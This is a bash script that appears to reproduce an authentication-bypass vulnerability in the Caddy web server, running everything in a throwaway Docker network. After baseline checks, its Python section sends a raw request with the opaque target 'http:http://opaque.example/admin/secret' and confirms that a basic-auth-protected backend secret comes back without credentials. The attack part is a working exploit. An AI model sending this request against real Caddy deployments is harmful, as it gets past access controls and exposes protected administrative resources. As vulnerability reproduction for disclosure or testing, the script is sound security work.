#!/usr/bin/env bash
set -euo pipefail

PORT="${PORT:-34781}"
IP="${IP:-172.31.2.11}"
SUFFIX="$$"
NET="lane-appsnext3-repro-net-${SUFFIX}"
BACKEND="lane-appsnext3-repro-backend-${SUFFIX}"
CADDY="lane-appsnext3-repro-caddy-${SUFFIX}"
WORK="$(mktemp -d /tmp/opencode/lane-appsnext3/repro.XXXXXX)"
CADDY_IMAGE="caddy:2.11.9"
NGINX_IMAGE="nginx:alpine"

cleanup() {
	docker rm -f "$CADDY" "$BACKEND" >/dev/null 2>&1 || true
	docker network rm "$NET" >/dev/null 2>&1 || true
	rm -rf "$WORK"
}
trap cleanup EXIT

cat > "$WORK/nginx.conf" <<'NGINX'
server {
	listen 9000;
	server_name _;

	location = /public {
		default_type text/plain;
		return 200 "PUBLIC_OK\n";
	}

	location = /admin/secret {
		default_type text/plain;
		return 200 "ADMIN_SECRET_FROM_BACKEND\n";
	}

	location / {
		return 404;
	}
}
NGINX

cat > "$WORK/Caddyfile" <<'CADDY'
{
	admin off
	auto_https off
}

:8080 {
	@admin path /admin/*
	basic_auth @admin {
		alice $2a$14$QBZ8uVIvAAGTgb44kDl2I.H2ayHN0Uc4X/lLhQE7nfnYGOxnffyhq
	}
	reverse_proxy lane-appsnext3-backend:9000
}
CADDY

echo "=== target image ==="
docker image inspect "$CADDY_IMAGE" --format 'tag={{.RepoTags}} digest={{index .RepoDigests 0}} created={{.Created}}'
docker run --rm "$CADDY_IMAGE" caddy version

echo "=== starting isolated stack on ${IP}:${PORT} ==="
docker network create "$NET" >/dev/null
docker run -d --name "$BACKEND" --network "$NET" --network-alias lane-appsnext3-backend \
	-v "$WORK/nginx.conf:/etc/nginx/conf.d/default.conf:ro" "$NGINX_IMAGE" >/dev/null
docker run -d --name "$CADDY" --network "$NET" -p "${IP}:${PORT}:8080" \
	-v "$WORK/Caddyfile:/etc/caddy/Caddyfile:ro" "$CADDY_IMAGE" >/dev/null

for attempt in $(seq 1 50); do
	if curl -fsS --max-time 2 --http1.1 "http://${IP}:${PORT}/public" >/dev/null 2>&1; then
		break
	fi
	sleep 0.2
	if [ "$attempt" = 50 ]; then
		echo "stack failed to become ready" >&2
		docker logs "$CADDY" >&2 || true
		exit 1
	fi
done

echo "=== baseline: public path ==="
curl -sS -i --max-time 5 --http1.1 "http://${IP}:${PORT}/public"

echo "=== baseline: protected /admin/secret without credentials ==="
status="$(curl -sS -o "$WORK/noauth.body" -w '%{http_code}' --max-time 5 --http1.1 "http://${IP}:${PORT}/admin/secret")"
echo "HTTP status: ${status}"
test "$status" = "401"

echo "=== baseline: protected /admin/secret with credentials ==="
curl -sS -i --max-time 5 --http1.1 -u 'alice:S3cretLiveProof' "http://${IP}:${PORT}/admin/secret"

echo "=== attack: opaque absolute-URI request target, no credentials ==="
python3 - "$IP" "$PORT" <<'PY'
import socket
import sys

ip = sys.argv[1]
port = int(sys.argv[2])
request = (
    b"GET http:http://opaque.example/admin/secret HTTP/1.1\r\n"
    b"Host: " + ip.encode() + b":" + str(port).encode() + b"\r\n"
    b"Connection: close\r\n\r\n"
)
with socket.create_connection((ip, port), timeout=5) as sock:
    sock.sendall(request)
    response = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        response += chunk
sys.stdout.buffer.write(response)
if not response.startswith(b"HTTP/1.1 200 "):
    raise SystemExit("opaque request did not return 200")
if b"ADMIN_SECRET_FROM_BACKEND" not in response:
    raise SystemExit("opaque request did not return backend admin secret")
PY

echo "=== backend nginx access log (shows absolute-URI request line) ==="
docker logs "$BACKEND" 2>&1 | grep 'GET '

echo "=== PASS: Caddy path guard bypassed by opaque request target ==="
